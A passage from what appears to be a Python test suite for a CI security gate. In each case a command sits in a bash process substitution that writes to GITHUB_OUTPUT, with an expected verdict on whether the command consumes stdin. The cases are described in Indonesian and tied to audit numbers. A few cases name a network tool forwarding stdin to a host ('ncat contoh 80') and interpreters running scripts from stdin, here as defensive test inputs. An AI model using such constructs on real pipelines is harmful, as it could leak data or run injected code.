                        'gpg dekripsi berkas operand membaca berkas itu: gerbang lolos (Audit 1756)', True)

    skenario_substitusi(tmp, 'sub847',
                        '> >(hexdump -C; cat >> "$GITHUB_OUTPUT")',
                        'hexdump tanpa berkas membaca stdin: gerbang gagal (Audit 1757)', False)

    skenario_substitusi(tmp, 'sub848',
                        '> >(hexdump berkas.bin; cat >> "$GITHUB_OUTPUT")',
                        'hexdump berkas operand menampilkan berkas itu: gerbang lolos (Audit 1757)', True)

    skenario_substitusi(tmp, 'sub849',
                        '> >(xxd -; cat >> "$GITHUB_OUTPUT")',
                        'xxd dengan infile - membaca stdin: gerbang gagal (Audit 1758)', False)

    skenario_substitusi(tmp, 'sub850',
                        '> >(xxd berkas.bin; cat >> "$GITHUB_OUTPUT")',
                        'xxd berkas operand membaca berkas itu: gerbang lolos (Audit 1758)', True)

    skenario_substitusi(tmp, 'sub851',
                        '> >(pwsh -NoExit -Version; cat >> "$GITHUB_OUTPUT")',
                        '-Version pwsh mengabaikan parameter lain walau disebut belakangan: gerbang lolos (Audit 1759)', True)

    skenario_substitusi(tmp, 'sub852',
                        '> >(pwsh -File - -Version; cat >> "$GITHUB_OUTPUT")',
                        '-Version pwsh sesudah -File - tetap informasional: gerbang lolos (Audit 1759)', True)

    skenario_substitusi(tmp, 'sub853',
                        '> >(powershell -Version -Command -; cat >> "$GITHUB_OUTPUT")',
                        'nilai -Version powershell bersaklar bukan versi sah, host galat: gerbang lolos (Audit 1760)', True)

    skenario_substitusi(tmp, 'sub854',
                        '> >(powershell -Version 5.1; cat >> "$GITHUB_OUTPUT")',
                        'powershell -Version bernilai sah interaktif membaca stdin: gerbang gagal (Audit 1760)', False)

    skenario_substitusi(tmp, 'sub855',
                        '> >(pwsh -Versionx; cat >> "$GITHUB_OUTPUT")',
                        'perpanjangan nama -Version bukan parameter pwsh: gerbang lolos (Audit 1761)', True)

    skenario_substitusi(tmp, 'sub856',
                        '> >(pwsh -ver; cat >> "$GITHUB_OUTPUT")',
                        'awalan unik -ver terikat sebagai -Version informasional: gerbang lolos (Audit 1762)', True)

    skenario_substitusi(tmp, 'sub857',
                        '> >(zip arsip.zip -; cat >> "$GITHUB_OUTPUT")',
                        'zip mengarsipkan berkas masukan - dari stdin: gerbang gagal (Audit 1763)', False)

    skenario_substitusi(tmp, 'sub858',
                        '> >(zip arsip.zip berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'zip berkas masukan biasa membaca berkas itu: gerbang lolos (Audit 1763)', True)

    skenario_substitusi(tmp, 'sub859',
                        '> >(less +10 berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'less +N beroperand berkas membuka berkasnya: gerbang lolos (Audit 1764)', True)

    skenario_substitusi(tmp, 'sub860',
                        '> >(less +10; cat >> "$GITHUB_OUTPUT")',
                        'less +N tanpa berkas membaca stdin: gerbang gagal (Audit 1764)', False)

    skenario_substitusi(tmp, 'sub861',
                        '> >(cpio -o; cat >> "$GITHUB_OUTPUT")',
                        'cpio copy-out membaca daftar nama dari stdin: gerbang gagal (Audit 1765)', False)

    skenario_substitusi(tmp, 'sub862',
                        '> >(cpio -i -F arsip.cpio; cat >> "$GITHUB_OUTPUT")',
                        'cpio copy-in ber-F berkas membaca arsip itu: gerbang lolos (Audit 1765)', True)

    skenario_substitusi(tmp, 'sub863',
                        '> >(pax -r; cat >> "$GITHUB_OUTPUT")',
                        'pax mode read membaca arsip dari stdin: gerbang gagal (Audit 1766)', False)

    skenario_substitusi(tmp, 'sub864',
                        '> >(pax -r -f arsip.pax; cat >> "$GITHUB_OUTPUT")',
                        'pax read ber-f berkas membaca arsip itu: gerbang lolos (Audit 1766)', True)

    skenario_substitusi(tmp, 'sub865',
                        '> >(pg; cat >> "$GITHUB_OUTPUT")',
                        'pg tanpa berkas membaca stdin: gerbang gagal (Audit 1767)', False)

    skenario_substitusi(tmp, 'sub866',
                        '> >(bat -; cat >> "$GITHUB_OUTPUT")',
                        'bat dengan FILE - membaca stdin: gerbang gagal (Audit 1768)', False)

    skenario_substitusi(tmp, 'sub867',
                        '> >(bat berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'bat ber-FILE berkas menampilkan berkas itu: gerbang lolos (Audit 1768)', True)

    skenario_substitusi(tmp, 'sub868',
                        '> >(lzip -dc; cat >> "$GITHUB_OUTPUT")',
                        'lzip tanpa berkas membuka dari stdin: gerbang gagal (Audit 1769)', False)

    skenario_substitusi(tmp, 'sub869',
                        '> >(lz4 -dc; cat >> "$GITHUB_OUTPUT")',
                        'lz4 tanpa berkas membuka dari stdin: gerbang gagal (Audit 1770)', False)

    skenario_substitusi(tmp, 'sub870',
                        '> >(rpm2cpio; cat >> "$GITHUB_OUTPUT")',
                        'rpm2cpio tanpa argumen membaca aliran RPM dari stdin: gerbang gagal (Audit 1771)', False)

    skenario_substitusi(tmp, 'sub871',
                        '> >(7z a -si arsip.7z; cat >> "$GITHUB_OUTPUT")',
                        '7z a -si membaca data dari stdin: gerbang gagal (Audit 1772)', False)

    skenario_substitusi(tmp, 'sub872',
                        '> >(pwsh -ve; cat >> "$GITHUB_OUTPUT")',
                        'awalan unik -ve terikat sebagai -Version pwsh informasional: gerbang lolos (Audit 1773)', True)

    skenario_substitusi(tmp, 'sub873',
                        '> >(powershell -ver 5.1; cat >> "$GITHUB_OUTPUT")',
                        'awalan -ver pada powershell adalah -Version bernilai, interaktif: gerbang gagal (Audit 1774)', False)

    skenario_substitusi(tmp, 'sub874',
                        '> >(hexdump -f -; cat >> "$GITHUB_OUTPUT")',
                        'nilai -f hexdump adalah berkas format harfiah, bukan stdin: gerbang lolos (Audit 1775)', True)

    skenario_substitusi(tmp, 'sub875',
                        '> >(cpio -i -F -; cat >> "$GITHUB_OUTPUT")',
                        'nilai -F cpio berupa - adalah berkas harfiah, bukan stdin: gerbang lolos (Audit 1780)', True)

    skenario_substitusi(tmp, 'sub876',
                        '> >(7z a -siNama; cat >> "$GITHUB_OUTPUT")',
                        '7z a -si tanpa nama arsip gugur sebelum membaca stdin: gerbang lolos (Audit 1781)', True)

    skenario_substitusi(tmp, 'sub877',
                        '> >(7z a -- -si; cat >> "$GITHUB_OUTPUT")',
                        '-si sesudah -- pada 7z adalah nama berkas, bukan saklar: gerbang lolos (Audit 1782)', True)

    skenario_substitusi(tmp, 'sub878',
                        '> >(7z u -si arsip.7z; cat >> "$GITHUB_OUTPUT")',
                        '7z u -si membaca data dari stdin untuk update: gerbang gagal (Audit 1783)', False)

    skenario_substitusi(tmp, 'sub879',
                        '> >(7za a -si arsip.7z; cat >> "$GITHUB_OUTPUT")',
                        'varian 7za dengan a -si membaca stdin seperti 7z: gerbang gagal (Audit 1784)', False)

    skenario_substitusi(tmp, 'sub880',
                        '> >(powershell -v; cat >> "$GITHUB_OUTPUT")',
                        '-v bukan alias pada powershell.exe, host keluar tanpa sesi: gerbang lolos (Audit 1785)', True)

    skenario_substitusi(tmp, 'sub881',
                        '> >(cpio -i -Farsip.cpio; cat >> "$GITHUB_OUTPUT")',
                        'nilai -F cpio menempel adalah berkas arsip, bukan stdin: gerbang lolos (Audit 1786)', True)

    skenario_substitusi(tmp, 'sub882',
                        '> >(7z a @daftar.txt -si; cat >> "$GITHUB_OUTPUT")',
                        '@listfile bukan nama arsip 7z - tanpa arsip perintah gugur: gerbang lolos (Audit 1787)', True)

    skenario_substitusi(tmp, 'sub883',
                        '> >(bun --cwd /tmp -; cat >> "$GITHUB_OUTPUT")',
                        "nilai opsi global bun dilompati, '-' adalah skrip stdin: gerbang gagal (Audit 1788)", False)

    skenario_substitusi(tmp, 'sub884',
                        '> >(bun -e x -; cat >> "$GITHUB_OUTPUT")',
                        "sesudah -e, '-' adalah argumen posisi skrip eval: gerbang lolos (Audit 1789)", True)

    skenario_substitusi(tmp, 'sub885',
                        '> >(sftp -; cat >> "$GITHUB_OUTPUT")',
                        "operand '-' pada sftp adalah host tak sah, sftp keluar: gerbang lolos (Audit 1790)", True)

    skenario_substitusi(tmp, 'sub886',
                        '> >(sftp -o - host; cat >> "$GITHUB_OUTPUT")',
                        "nilai -o berupa '-' fatal di konfigurasi ssh: gerbang lolos (Audit 1791)", True)

    skenario_substitusi(tmp, 'sub887',
                        '> >(sftp -b - -b berkas.txt host; cat >> "$GITHUB_OUTPUT")',
                        '-b kedua pada sftp ditolak OpenSSH saat parsing: gerbang lolos (Audit 1792)', True)

    skenario_substitusi(tmp, 'sub888',
                        '> >(dc berkas.dc -; cat >> "$GITHUB_OUTPUT")',
                        "operand '-' dc sesudah berkas tetap aliran stdin: gerbang gagal (Audit 1793)", False)

    skenario_substitusi(tmp, 'sub889',
                        '> >(dc -e2p; cat >> "$GITHUB_OUTPUT")',
                        'nilai menempel -e pada dc adalah ekspresi aksi: gerbang lolos (Audit 1794)', True)

    skenario_substitusi(tmp, 'sub890',
                        '> >(xargs dc berkas.dc; cat >> "$GITHUB_OUTPUT")',
                        'xargs tanpa -a di depan perintah khusus tetap menguras untuk itemnya: gerbang gagal (Audit 1796)', False)

    skenario_substitusi(tmp, 'sub891',
                        '> >(cpio -iFarsip.cpio; cat >> "$GITHUB_OUTPUT")',
                        'cluster cpio dengan -F di tengah token adalah arsip berkas: gerbang lolos (Audit 1797)', True)

    skenario_substitusi(tmp, 'sub892',
                        '> >(7z a -si -- arsip.7z; cat >> "$GITHUB_OUTPUT")',
                        'nama arsip 7z sah sesudah -- dan -si tetap aktif: gerbang gagal (Audit 1798)', False)

    skenario_substitusi(tmp, 'sub893',
                        '> >(column -t; cat >> "$GITHUB_OUTPUT")',
                        'column tanpa berkas membaca stdin untuk ditabelkan: gerbang gagal (Audit 1801)', False)

    skenario_substitusi(tmp, 'sub894',
                        '> >(gzcat; cat >> "$GITHUB_OUTPUT")',
                        'gzcat adalah zcat - tanpa operand membaca aliran dari stdin: gerbang gagal (Audit 1802)', False)

    skenario_substitusi(tmp, 'sub895',
                        '> >(uuencode laporan.bin; cat >> "$GITHUB_OUTPUT")',
                        'satu-satunya operand uuencode adalah nama keluaran, masukan dari stdin: gerbang gagal (Audit 1803)', False)

    skenario_substitusi(tmp, 'sub896',
                        '> >(uudecode; cat >> "$GITHUB_OUTPUT")',
                        'uudecode tanpa FILE membaca stdin: gerbang gagal (Audit 1804)', False)

    skenario_substitusi(tmp, 'sub897',
                        '> >(plzip; cat >> "$GITHUB_OUTPUT")',
                        'plzip tanpa berkas mengompres dari stdin: gerbang gagal (Audit 1806)', False)

    skenario_substitusi(tmp, 'sub898',
                        '> >(lbzcat; cat >> "$GITHUB_OUTPUT")',
                        'lbzcat tanpa FILE adalah filter dekompresi stdin: gerbang gagal (Audit 1807)', False)

    skenario_substitusi(tmp, 'sub899',
                        '> >(pixz -t; cat >> "$GITHUB_OUTPUT")',
                        'pixz beropsi saja tetap memakai stdin: gerbang gagal (Audit 1808)', False)

    skenario_substitusi(tmp, 'sub900',
                        '> >(compress; cat >> "$GITHUB_OUTPUT")',
                        'compress tanpa berkas mengompres stdin: gerbang gagal (Audit 1809)', False)

    skenario_substitusi(tmp, 'sub901',
                        '> >(brotli; cat >> "$GITHUB_OUTPUT")',
                        'brotli tanpa berkas membaca stdin: gerbang gagal (Audit 1810)', False)

    skenario_substitusi(tmp, 'sub902',
                        '> >(lzop; cat >> "$GITHUB_OUTPUT")',
                        'lzop tanpa berkas mengompres stdin: gerbang gagal (Audit 1811)', False)

    skenario_substitusi(tmp, 'sub903',
                        '> >(lziprecover; cat >> "$GITHUB_OUTPUT")',
                        'lziprecover tanpa berkas mendekompres dari stdin: gerbang gagal (Audit 1812)', False)

    skenario_substitusi(tmp, 'sub904',
                        '> >(dos2unix; cat >> "$GITHUB_OUTPUT")',
                        'dos2unix tanpa FILE adalah filter stdin: gerbang gagal (Audit 1813)', False)

    skenario_substitusi(tmp, 'sub905',
                        '> >(sponge berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'sponge selalu menyedot stdin, operandnya berkas keluaran: gerbang gagal (Audit 1814)', False)

    skenario_substitusi(tmp, 'sub906',
                        '> >(ts -i; cat >> "$GITHUB_OUTPUT")',
                        'ts memberi stempel waktu pada aliran stdin: gerbang gagal (Audit 1815)', False)

    skenario_substitusi(tmp, 'sub907',
                        '> >(vipe; cat >> "$GITHUB_OUTPUT")',
                        'vipe membaca seluruh stdin ke editor: gerbang gagal (Audit 1816)', False)

    skenario_substitusi(tmp, 'sub908',
                        '> >(pee cat; cat >> "$GITHUB_OUTPUT")',
                        'pee menyalurkan stdin ke pipa-pipa tujuannya: gerbang gagal (Audit 1817)', False)

    skenario_substitusi(tmp, 'sub909',
                        '> >(recode utf8..latin1; cat >> "$GITHUB_OUTPUT")',
                        'recode dengan request tanpa FILE adalah filter stdin: gerbang gagal (Audit 1818)', False)

    skenario_substitusi(tmp, 'sub910',
                        '> >(plzip --threads 2; cat >> "$GITHUB_OUTPUT")',
                        'nilai --threads plzip bukan operand - tanpa berkas ia membaca stdin: gerbang gagal (Audit 1819)', False)

    skenario_substitusi(tmp, 'sub911',
                        '> >(lbzip2 -n 4; cat >> "$GITHUB_OUTPUT")',
                        'nilai -n lbzip2 bukan operand - tanpa FILE ia filter stdin: gerbang gagal (Audit 1820, dikoreksi Audit 1866)', False)

    skenario_substitusi(tmp, 'sub912',
                        '> >(pixz -p 2; cat >> "$GITHUB_OUTPUT")',
                        'nilai -p pixz bukan operand - tanpa INPUT ia memakai stdin: gerbang gagal (Audit 1821)', False)

    skenario_substitusi(tmp, 'sub913',
                        '> >(compress -b 12; cat >> "$GITHUB_OUTPUT")',
                        'nilai -b compress bukan operand - tanpa berkas stdin dikompres: gerbang gagal (Audit 1822)', False)

    skenario_substitusi(tmp, 'sub914',
                        '> >(brotli -q 11; cat >> "$GITHUB_OUTPUT")',
                        'nilai -q brotli bukan operand - tanpa berkas ia membaca stdin: gerbang gagal (Audit 1823)', False)

    skenario_substitusi(tmp, 'sub915',
                        '> >(lzop -o out; cat >> "$GITHUB_OUTPUT")',
                        'nilai -o lzop bukan operand - tanpa berkas ia mengompres stdin: gerbang gagal (Audit 1824)', False)

    skenario_substitusi(tmp, 'sub916',
                        '> >(dos2unix -c mac; cat >> "$GITHUB_OUTPUT")',
                        'nilai -c dos2unix bukan operand - tanpa FILE ia filter stdin: gerbang gagal (Audit 1825)', False)

    skenario_substitusi(tmp, 'sub917',
                        '> >(recode -x latin1 utf8..latin1; cat >> "$GITHUB_OUTPUT")',
                        '-x recode menelan nilai charset - request tanpa FILE adalah filter stdin: gerbang gagal (Audit 1826)', False)

    skenario_substitusi(tmp, 'sub918',
                        '> >(yq .a; cat >> "$GITHUB_OUTPUT")',
                        'yq dengan ekspresi tanpa berkas membaca stdin: gerbang gagal (Audit 1827)', False)

    skenario_substitusi(tmp, 'sub919',
                        '> >(fq .; cat >> "$GITHUB_OUTPUT")',
                        'fq dengan ekspresi tanpa berkas membaca stdin seperti jq: gerbang gagal (Audit 1828)', False)

    skenario_substitusi(tmp, 'sub920',
                        '> >(dasel -r json .; cat >> "$GITHUB_OUTPUT")',
                        'dasel tanpa -f membaca stdin, operandnya selektor: gerbang gagal (Audit 1829)', False)

    skenario_substitusi(tmp, 'sub921',
                        '> >(mlr --csv cut -f a; cat >> "$GITHUB_OUTPUT")',
                        'mlr tanpa nama berkas membaca stdin, -f a milik kata kerja: gerbang gagal (Audit 1830)', False)

    skenario_substitusi(tmp, 'sub922',
                        '> >(sd lama baru; cat >> "$GITHUB_OUTPUT")',
                        'dua operand sd adalah pola dan pengganti - tanpa berkas ia filter stdin: gerbang gagal (Audit 1831)', False)

    skenario_substitusi(tmp, 'sub923',
                        '> >(choose -f : 0; cat >> "$GITHUB_OUTPUT")',
                        'choose membaca stdin, -f-nya pemisah bidang bukan berkas: gerbang gagal (Audit 1832)', False)

    skenario_substitusi(tmp, 'sub924',
                        '> >(hck -f 1; cat >> "$GITHUB_OUTPUT")',
                        'hck tanpa berkas membaca stdin seperti cut: gerbang gagal (Audit 1833)', False)

    skenario_substitusi(tmp, 'sub925',
                        '> >(hexyl -n 16; cat >> "$GITHUB_OUTPUT")',
                        'hexyl tanpa FILE membaca stdin, -n opsi bernilai: gerbang gagal (Audit 1834)', False)

    skenario_substitusi(tmp, 'sub926',
                        '> >(ncat contoh 80; cat >> "$GITHUB_OUTPUT")',
                        'ncat meneruskan stdin ke koneksi seperti nc: gerbang gagal (Audit 1835)', False)

    skenario_substitusi(tmp, 'sub927',
                        '> >(aria2c -i -; cat >> "$GITHUB_OUTPUT")',
                        'aria2c -i - membaca daftar URI dari stdin: gerbang gagal (Audit 1836)', False)

    skenario_substitusi(tmp, 'sub928',
                        '> >(envsubst; cat >> "$GITHUB_OUTPUT")',
                        'envsubst selalu menyalin stdin ke stdout: gerbang gagal (Audit 1837)', False)

    skenario_substitusi(tmp, 'sub929',
                        '> >(write tasirin; cat >> "$GITHUB_OUTPUT")',
                        'write membaca baris dari stdin untuk terminal penerima: gerbang gagal (Audit 1838)', False)

    skenario_substitusi(tmp, 'sub930',
                        '> >(xz --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list xz bukan operand - tanpa berkas ia membaca stdin: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub931',
                        '> >(lzma --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list lzma bukan operand - tanpa berkas ia membaca stdin: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub932',
                        '> >(unxz --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list unxz bukan operand: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub933',
                        '> >(xzcat --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list xzcat bukan operand: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub934',
                        '> >(lzcat --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list lzcat bukan operand: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub935',
                        '> >(unlzma --block-list 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --block-list unlzma bukan operand: gerbang gagal (Audit 1839)', False)

    skenario_substitusi(tmp, 'sub936',
                        '> >(xz --memlimit 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'nilai --memlimit xz bukan operand: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub937',
                        '> >(xz --memlimit-compress 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'keluarga --memlimit xz seragam di semua entri: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub938',
                        '> >(unxz --memlimit-compress 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'unxz memuat --memlimit-compress: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub939',
                        '> >(lzma --memlimit 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'lzma memuat --memlimit: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub940',
                        '> >(xzcat --memlimit-decompress 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'xzcat memuat --memlimit-decompress: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub941',
                        '> >(unlzma --memlimit 100MiB; cat >> "$GITHUB_OUTPUT")',
                        'unlzma memuat --memlimit: gerbang gagal (Audit 1840)', False)

    skenario_substitusi(tmp, 'sub942',
                        '> >(unxz -C crc32; cat >> "$GITHUB_OUTPUT")',
                        '-C unxz bernilai nama checksum: gerbang gagal (Audit 1841)', False)

    skenario_substitusi(tmp, 'sub943',
                        '> >(xzcat --check crc32; cat >> "$GITHUB_OUTPUT")',
                        '--check xzcat bernilai: gerbang gagal (Audit 1841)', False)

    skenario_substitusi(tmp, 'sub944',
                        '> >(unlzma -T 2; cat >> "$GITHUB_OUTPUT")',
                        'unlzma entri penuh menyamai lzma - -T bernilai: gerbang gagal (Audit 1842)', False)

    skenario_substitusi(tmp, 'sub945',
                        '> >(unlzma --threads 2; cat >> "$GITHUB_OUTPUT")',
                        '--threads unlzma bernilai: gerbang gagal (Audit 1842)', False)

    skenario_substitusi(tmp, 'sub946',
                        '> >(unlzma -C crc32; cat >> "$GITHUB_OUTPUT")',
                        '-C unlzma bernilai: gerbang gagal (Audit 1842)', False)

    skenario_substitusi(tmp, 'sub947',
                        '> >(derdump -o hasil; cat >> "$GITHUB_OUTPUT")',
                        '-o derdump berkas keluaran bernilai - tanpa operand ia membaca stdin: gerbang gagal (Audit 1843)', False)

    skenario_substitusi(tmp, 'sub948',
                        '> >(unbrotli -o hasil; cat >> "$GITHUB_OUTPUT")',
                        'unbrotli berbagi entri brotli - -o bernilai: gerbang gagal (Audit 1844)', False)

    skenario_substitusi(tmp, 'sub949',
                        '> >(unbrotli -w 22; cat >> "$GITHUB_OUTPUT")',
                        '-w unbrotli bernilai: gerbang gagal (Audit 1844)', False)

    skenario_substitusi(tmp, 'sub950',
                        '> >(brcat -o hasil; cat >> "$GITHUB_OUTPUT")',
                        'brcat berbagi entri brotli: gerbang gagal (Audit 1844)', False)

    skenario_substitusi(tmp, 'sub951',
                        '> >(lbzcat -n 4; cat >> "$GITHUB_OUTPUT")',
                        'lbzcat berbagi entri lbzip2 - -n bernilai: gerbang gagal (Audit 1845, dikoreksi Audit 1866)', False)

    skenario_substitusi(tmp, 'sub952',
                        '> >(lbunzip2 -n 4; cat >> "$GITHUB_OUTPUT")',
                        'lbunzip2 berbagi entri lbzip2 - -n bernilai: gerbang gagal (Audit 1845, dikoreksi Audit 1866)', False)

    skenario_substitusi(tmp, 'sub953',
                        '> >(lbunzip2 --block-size 900; cat >> "$GITHUB_OUTPUT")',
                        '--block-size bukan opsi lbunzip2 - 900 operand berkas: gerbang lolos (Audit 1845, dikoreksi Audit 1866)', True)

    skenario_substitusi(tmp, 'sub954',
                        '> >(lziprecover -o hasil; cat >> "$GITHUB_OUTPUT")',
                        '-o lziprecover berkas keluaran bernilai - tanpa FILE ia mendekompresi stdin: gerbang gagal (Audit 1846)', False)

    skenario_substitusi(tmp, 'sub955',
                        '> >(lziprecover --output hasil; cat >> "$GITHUB_OUTPUT")',
                        '--output lziprecover bernilai: gerbang gagal (Audit 1846)', False)

    skenario_substitusi(tmp, 'sub956',
                        '> >(zstd --output-dir-flat dir; cat >> "$GITHUB_OUTPUT")',
                        '--output-dir-flat zstd bernilai direktori: gerbang gagal (Audit 1847)', False)

    skenario_substitusi(tmp, 'sub957',
                        '> >(zstd --patch-from ref; cat >> "$GITHUB_OUTPUT")',
                        '--patch-from zstd bernilai berkas rujukan: gerbang gagal (Audit 1847)', False)

    skenario_substitusi(tmp, 'sub958',
                        '> >(unzstd --output-dir-flat dir; cat >> "$GITHUB_OUTPUT")',
                        'unzstd memuat --output-dir-flat: gerbang gagal (Audit 1847)', False)

    skenario_substitusi(tmp, 'sub959',
                        '> >(zstdmt --output-dir-mirror dir; cat >> "$GITHUB_OUTPUT")',
                        'zstdmt memuat --output-dir-mirror: gerbang gagal (Audit 1847)', False)

    skenario_substitusi(tmp, 'sub960',
                        '> >(zstdcat --output-dir-flat dir; cat >> "$GITHUB_OUTPUT")',
                        'zstdcat memuat --output-dir-flat: gerbang gagal (Audit 1847)', False)

    skenario_substitusi(tmp, 'sub961',
                        '> >(mlr --from stdin.csv cat; cat >> "$GITHUB_OUTPUT")',
                        '--from mlr menamai berkas masukan - stdin tak dibaca: gerbang lolos (Audit 1848)', True)

    skenario_substitusi(tmp, 'sub962',
                        '> >(mlr --from a.dat --from b.dat cat; cat >> "$GITHUB_OUTPUT")',
                        '--from ganda mlr tetap berkas: gerbang lolos (Audit 1848)', True)

    skenario_substitusi(tmp, 'sub963',
                        '> >(mlr --from - cat; cat >> "$GITHUB_OUTPUT")',
                        '--from - mlr berarti stdin: gerbang gagal (Audit 1848)', False)

    skenario_substitusi(tmp, 'sub964',
                        '> >(mlr --ofmt %.3f cat; cat >> "$GITHUB_OUTPUT")',
                        'nilai --ofmt mlr ditelan, bukan berkas: gerbang gagal (Audit 1849)', False)

    skenario_substitusi(tmp, 'sub965',
                        '> >(mlr --seed 42 stats1 -a mean -f harga; cat >> "$GITHUB_OUTPUT")',
                        'nilai --seed mlr ditelan sebelum kata kerja: gerbang gagal (Audit 1849)', False)

    skenario_substitusi(tmp, 'sub966',
                        '> >(mlr --tz UTC cat; cat >> "$GITHUB_OUTPUT")',
                        'nilai --tz mlr ditelan: gerbang gagal (Audit 1849)', False)

    skenario_substitusi(tmp, 'sub3229',
                        '> >(mlr --prepipe cat cat; cat >> "$GITHUB_OUTPUT")',
                        "nilai --prepipe mlr ditelan: gerbang gagal (Audit 3229)", False)

    skenario_substitusi(tmp, 'sub3229b',
                        '> >(mlr --prepipe gunzip cat; cat >> "$GITHUB_OUTPUT")',
                        "nilai --prepipe mlr gunzip ditelan: gerbang gagal (Audit 3229)", False)

    skenario_substitusi(tmp, 'sub3229c',
                        '> >(mlr --prepipe cat cut -f a; cat >> "$GITHUB_OUTPUT")',
                        "nilai --prepipe mlr, kata kerja cut: gerbang gagal (Audit 3229)", False)

    skenario_substitusi(tmp, 'sub3229d',
                        '> >(mlr --prepipe cat data.csv; cat >> "$GITHUB_OUTPUT")',
                        'mlr --prepipe cat membaca berkas: gerbang lolos (Audit 3229)', True)

    skenario_substitusi(tmp, 'sub3229e',
                        '> >(mlr --prepipe cat; cat >> "$GITHUB_OUTPUT")',
                        'mlr --prepipe cat tanpa berkas: gerbang gagal (Audit 3229)', False)

    skenario_substitusi(tmp, 'sub967',
                        '> >(mlr --load skrip.mlr put \'$x=1\'; cat >> "$GITHUB_OUTPUT")',
                        '--load mlr berkas skrip DSL dan operand put ekspresi - tanpa berkas masukan membaca stdin: gerbang gagal (Audit 1849)', False)

    skenario_substitusi(tmp, 'sub968',
                        '> >(mlr --csv put \'$x=1\'; cat >> "$GITHUB_OUTPUT")',
                        'operand pertama put adalah ekspresi DSL, bukan berkas: gerbang gagal (Audit 1849)', False)

    skenario_substitusi(tmp, 'sub969',
                        '> >(mlr --mfrom data.csv cat; cat >> "$GITHUB_OUTPUT")',
                        '--mfrom mlr menamai berkas masukan: gerbang lolos (Audit 1849)', True)

    skenario_substitusi(tmp, 'sub970',
                        '> >(dasel -f stdin .; cat >> "$GITHUB_OUTPUT")',
                        'nilai harfiah stdin pada -f dasel berarti stdin: gerbang gagal (Audit 1850)', False)

    skenario_substitusi(tmp, 'sub971',
                        '> >(dasel --file=stdin .; cat >> "$GITHUB_OUTPUT")',
                        '--file=stdin dasel berarti stdin: gerbang gagal (Audit 1850)', False)

    skenario_substitusi(tmp, 'sub972',
                        '> >(dasel -f - .; cat >> "$GITHUB_OUTPUT")',
                        'dasel tak memperlakukan - sebagai stdin - -f apa pun berkas: gerbang lolos (Audit 1850)', True)

    skenario_substitusi(tmp, 'sub973',
                        '> >(yq -f -; cat >> "$GITHUB_OUTPUT")',
                        "yq -f = --front-matter, bukan from-file: 'yq -f -' membaca stdin: gerbang menolak (Audit 1851, dibalik Audit 2500)", False)

    skenario_substitusi(tmp, 'sub974',
                        '> >(yq --from-file skrip.yq .; cat >> "$GITHUB_OUTPUT")',
                        '--from-file ada di yq: ekspresi dari berkas, operand berkas: gerbang lolos (Audit 1851, teks dikoreksi Audit 2500)', True)

    skenario_substitusi(tmp, 'sub975',
                        '> >(xz -S .zz; cat >> "$GITHUB_OUTPUT")',
                        '-S xz bernilai sufiks - tanpa berkas ia membaca stdin: gerbang gagal (Audit 1852)', False)

    skenario_substitusi(tmp, 'sub976',
                        '> >(xz --suffix .zz; cat >> "$GITHUB_OUTPUT")',
                        '--suffix xz bernilai menyamai saudara xz lain: gerbang gagal (Audit 1852)', False)

    skenario_substitusi(tmp, 'sub977',
                        '> >(unxz --block-size 1MiB; cat >> "$GITHUB_OUTPUT")',
                        '--block-size unxz bernilai menyamai keluarga xz: gerbang gagal (Audit 1853)', False)

    skenario_substitusi(tmp, 'sub978',
                        '> >(derdump -i -; cat >> "$GITHUB_OUTPUT")',
                        'derdump -i - galat membuka - - tak membaca stdin: gerbang lolos (Audit 1854)', True)

    skenario_substitusi(tmp, 'sub979',
                        '> >(derdump -o hasil; cat >> "$GITHUB_OUTPUT")',
                        '-o derdump berkas keluaran - tanpa -i ia membaca stdin: gerbang gagal (Audit 1854)', False)

    skenario_substitusi(tmp, 'sub980',
                        '> >(mlr --files daftar.txt cat; cat >> "$GITHUB_OUTPUT")',
                        '--files mlr menamai berkas daftar masukan - stdin tak dibaca: gerbang lolos (Audit 1855)', True)

    skenario_substitusi(tmp, 'sub981',
                        '> >(mlr --files - cat; cat >> "$GITHUB_OUTPUT")',
                        '--files - mlr berarti stdin: gerbang gagal (Audit 1855)', False)

    skenario_substitusi(tmp, 'sub982',
                        '> >(mlr --ifs \';\' cat; cat >> "$GITHUB_OUTPUT")',
                        'nilai --ifs mlr pemisah bernilai, ditelan sebelum kata kerja: gerbang gagal (Audit 1856)', False)

    skenario_substitusi(tmp, 'sub983',
                        '> >(mlr --ofs \'|\' cat; cat >> "$GITHUB_OUTPUT")',
                        '--ofs mlr bernilai pemisah: gerbang gagal (Audit 1856)', False)

    skenario_substitusi(tmp, 'sub984',
                        '> >(mlr --rs lf cat; cat >> "$GITHUB_OUTPUT")',
                        '--rs mlr bernilai pemisah: gerbang gagal (Audit 1856)', False)

    skenario_substitusi(tmp, 'sub985',
                        '> >(mlr --ips-regex x cat; cat >> "$GITHUB_OUTPUT")',
                        '--ips-regex mlr bernilai pola pemisah: gerbang gagal (Audit 1856)', False)

    skenario_substitusi(tmp, 'sub986',
                        '> >(dasel -f=stdin .; cat >> "$GITHUB_OUTPUT")',
